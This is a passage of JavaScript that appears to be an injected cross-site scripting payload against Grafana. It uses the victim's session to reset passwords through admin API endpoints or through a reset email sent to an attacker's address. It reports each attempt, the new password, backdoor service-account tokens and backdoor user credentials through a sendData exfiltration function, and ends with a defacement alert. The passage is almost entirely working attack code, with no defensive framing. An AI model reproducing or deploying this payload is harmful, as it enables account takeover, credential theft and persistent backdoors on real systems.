            
            try {
                console.log(`[METHOD 1a] Trying PUT /api/admin/users/${userData.id}/password`);
                // Try admin API endpoint: PUT /api/admin/users/{id}/password
                const adminResetResponse = await fetch(`/api/admin/users/${userData.id}/password`, {
                    method: 'PUT',
                    credentials: 'include',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        password: CONFIG.newPassword
                    })
                });
                
                const adminResetData = await adminResetResponse.text();
                console.log(`[METHOD 1a] Response status: ${adminResetResponse.status}`);
                console.log(`[METHOD 1a] Response: ${adminResetData}`);
                
                await sendData({
                    type: 'account_takeover_attempt',
                    method: 'admin_api_password_reset',
                    endpoint: `/api/admin/users/${userData.id}/password`,
                    status: adminResetResponse.status,
                    response: adminResetData,
                    message: `Attempting Method 1a: Admin API Password Reset`
                });
                
                if (adminResetResponse.ok) {
                    takeoverSuccess = true;
                    takeoverMethod = 'admin_api_password_reset';
                    console.log('[METHOD 1a] ✓ SUCCESS! Password changed via Admin API');
                    await sendData({
                        type: 'account_takeover_success',
                        timestamp: new Date().toISOString(),
                        method: 'admin_api_password_reset',
                        methodName: 'Method 1a: Admin API Password Reset',
                        newPassword: CONFIG.newPassword,
                        success: true,
                        note: 'Password changed directly via Admin API. You can now login with new password.'
                    });
                } else {
                    failedMethods.push({
                        method: 'admin_api_password_reset',
                        endpoint: `/api/admin/users/${userData.id}/password`,
                        status: adminResetResponse.status,
                        error: adminResetData
                    });
                    console.log(`[METHOD 1a] ✗ FAILED: Status ${adminResetResponse.status}`);
                }
            } catch (e) {
                takeoverError = e.message;
            }
            
            // Try alternative admin endpoint if first one failed
            if (!takeoverSuccess) {
                console.log(`[METHOD 1b] Trying alternative endpoint: PUT /api/users/${userData.id}/password`);
                attemptedMethods.push('admin_api_password_reset_alt');
                try {
                    const adminResetResponse2 = await fetch(`/api/users/${userData.id}/password`, {
                        method: 'PUT',
                        credentials: 'include',
                        headers: {
                            'Content-Type': 'application/json'
                        },
                        body: JSON.stringify({
                            password: CONFIG.newPassword
                        })
                    });
                    
                    const adminResetData2 = await adminResetResponse2.text();
                    console.log(`[METHOD 1b] Response status: ${adminResetResponse2.status}`);
                    console.log(`[METHOD 1b] Response: ${adminResetData2}`);
                    
                    await sendData({
                        type: 'account_takeover_attempt',
                        method: 'admin_api_password_reset_alt',
                        endpoint: `/api/users/${userData.id}/password`,
                        status: adminResetResponse2.status,
                        response: adminResetData2,
                        message: `Attempting Method 1b: Alternative Admin API Password Reset`
                    });
                    
                    if (adminResetResponse2.ok) {
                        takeoverSuccess = true;
                        takeoverMethod = 'admin_api_password_reset_alt';
                        console.log('[METHOD 1b] ✓ SUCCESS! Password changed via Alternative Admin API');
                        await sendData({
                            type: 'account_takeover_success',
                            timestamp: new Date().toISOString(),
                            method: 'admin_api_password_reset_alt',
                            methodName: 'Method 1b: Alternative Admin API Password Reset',
                            newPassword: CONFIG.newPassword,
                            success: true
                        });
                    } else {
                        failedMethods.push({
                            method: 'admin_api_password_reset_alt',
                            endpoint: `/api/users/${userData.id}/password`,
                            status: adminResetResponse2.status,
                            error: adminResetData2
                        });
                        console.log(`[METHOD 1b] ✗ FAILED: Status ${adminResetResponse2.status}`);
                    }
                } catch (e) {
                    takeoverError = e.message;
                    console.log(`[METHOD 1b] ✗ ERROR: ${e.message}`);
                }
            }
        } else if (!userData.isGrafanaAdmin) {
            console.log('[METHOD 1] Skipped: User is not admin');
        }
        
        // ============================================
        // METHOD 2: Email Reset (Requires SMTP configured)
        // Step 1: Email already updated in Step 2 above
        // Step 2: Send reset email to attacker's email
        // NOTE: Skip if admin password reset already succeeded
        // ============================================
        if (!takeoverSuccess && CONFIG.updateEmail) {
            console.log('[METHOD 2] Attempting Email Reset...');
            attemptedMethods.push('email_reset');
            
            try {
                console.log(`[METHOD 2] Trying POST /api/user/password/send-reset-email`);
                const resetResponse = await fetch('/api/user/password/send-reset-email', {
                    method: 'POST',
                    credentials: 'include',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        userOrEmail: attackerEmail
                    })
                });
                
                const resetData = await resetResponse.text();
                console.log(`[METHOD 2] Response status: ${resetResponse.status}`);
                console.log(`[METHOD 2] Response: ${resetData}`);
                
                await sendData({
                    type: 'account_takeover_attempt',
                    method: 'email_reset',
                    endpoint: '/api/user/password/send-reset-email',
                    status: resetResponse.status,
                    response: resetData,
                    message: `Attempting Method 2: Email Reset (SMTP required)`
                });
                
                if (resetResponse.ok) {
                    takeoverSuccess = true;
                    takeoverMethod = 'email_reset';
                    console.log('[METHOD 2] ✓ SUCCESS! Password reset email sent');
                    await sendData({
                        type: 'account_takeover_success',
                        timestamp: new Date().toISOString(),
                        method: 'email_reset',
                        methodName: 'Method 2: Email Reset',
                        email: attackerEmail,
                        success: true,
                        note: 'Password reset email sent. Check your email inbox for reset link.'
                    });
                } else {
                    failedMethods.push({
                        method: 'email_reset',
                        endpoint: '/api/user/password/send-reset-email',
                        status: resetResponse.status,
                        error: resetData
                    });
                    console.log(`[METHOD 2] ✗ FAILED: Status ${resetResponse.status}`);
                }
            } catch (e) {
                takeoverError = e.message;
                console.log(`[METHOD 2] ✗ ERROR: ${e.message}`);
            }
        } else if (!CONFIG.updateEmail) {
            console.log('[METHOD 2] Skipped: updateEmail is disabled in CONFIG');
        }
        
        // ============================================
        // FINAL RESULT SUMMARY
        // ============================================
        console.log('\n[ACCOUNT TAKEOVER SUMMARY]');
        console.log('='.repeat(50));
        console.log(`Attempted methods: ${attemptedMethods.join(', ')}`);
        console.log(`Failed methods: ${failedMethods.length}`);
        if (failedMethods.length > 0) {
            failedMethods.forEach(fm => {
                console.log(`  - ${fm.method}${fm.step ? ' (' + fm.step + ')' : ''}: Status ${fm.status}`);
            });
        }
        
        if (takeoverSuccess) {
            console.log(`\n✓ SUCCESS! Account takeover completed via: ${takeoverMethod}`);
            if (serviceAccountSuccess) {
                console.log(`✓ Service Account backdoor also created BEFORE password reset`);
                console.log(`  - Service Account ID: ${serviceAccountId}`);
                console.log(`  - Backdoor Token: ${backdoorToken}`);
            }
            if (userAccountSuccess && userAccountInfo) {
                console.log(`✓ User Account backdoor also created BEFORE password reset`);
                console.log(`  - User Account ID: ${userAccountInfo.id}`);
                console.log(`  - Email: ${userAccountInfo.email}`);
                console.log(`  - Login: ${userAccountInfo.login}`);
                console.log(`  - Password: ${userAccountInfo.password}`);
            }
            console.log('='.repeat(50));
            
            await sendData({
                type: 'account_takeover_completed',
                timestamp: new Date().toISOString(),
                method: takeoverMethod,
                success: true,
                summary: 'Account takeover successful!',
                attemptedMethods: attemptedMethods,
                failedMethods: failedMethods,
                message: `Account takeover successful using ${takeoverMethod}`,
                backdoors: {
                    serviceAccount: serviceAccountSuccess ? {
                        id: serviceAccountId,
                        token: backdoorToken,
                        name: CONFIG.serviceAccount.name
                    } : null,
                    userAccount: userAccountSuccess ? {
                        id: userAccountInfo.id,
                        email: userAccountInfo.email,
                        login: userAccountInfo.login,
                        password: userAccountInfo.password,
                        name: userAccountInfo.name
                    } : null
                }
            });
        } else {
            console.log(`\n✗ FAILED: All methods failed`);
            console.log('='.repeat(50));
            console.log('Note: Email has been changed successfully.');
            console.log('You can try manual password reset on login page.');
            
            // Partial success: Email changed but password reset failed
            await sendData({
                type: 'account_takeover_partial',
                timestamp: new Date().toISOString(),
                email: attackerEmail,
                error: takeoverError || 'All methods failed',
                attemptedMethods: attemptedMethods,
                failedMethods: failedMethods,
                note: 'Email changed successfully! Since automatic password reset failed, use manual method: Go to login page -> Click "Forgot Password" -> Enter email: ' + attackerEmail + ' -> Check your email for reset link.',
                accountTakeoverPossible: true,
                nextSteps: [
                    '1. Email has been changed to: ' + attackerEmail,
                    '2. Go to Grafana login page',
                    '3. Click "Forgot Password"',
                    '4. Enter email: ' + attackerEmail,
                    '5. If SMTP is configured, check email inbox',
                    '6. If SMTP is not configured, you may need to configure it or use admin API'
                ],
                message: `Account takeover partially successful. Email changed but password reset failed. ${failedMethods.length} method(s) attempted, all failed.`
            });
        }
        
    } catch (error) {
        console.error('Account takeover failed:', error);
        await sendData({
            type: 'account_takeover_error',
            timestamp: new Date().toISOString(),
            error: error.message,
            stack: error.stack,
            url: window.location.href
        });
    } finally {
        // Show final pop-up alert
        alert('Zyren was here');
    }
})();

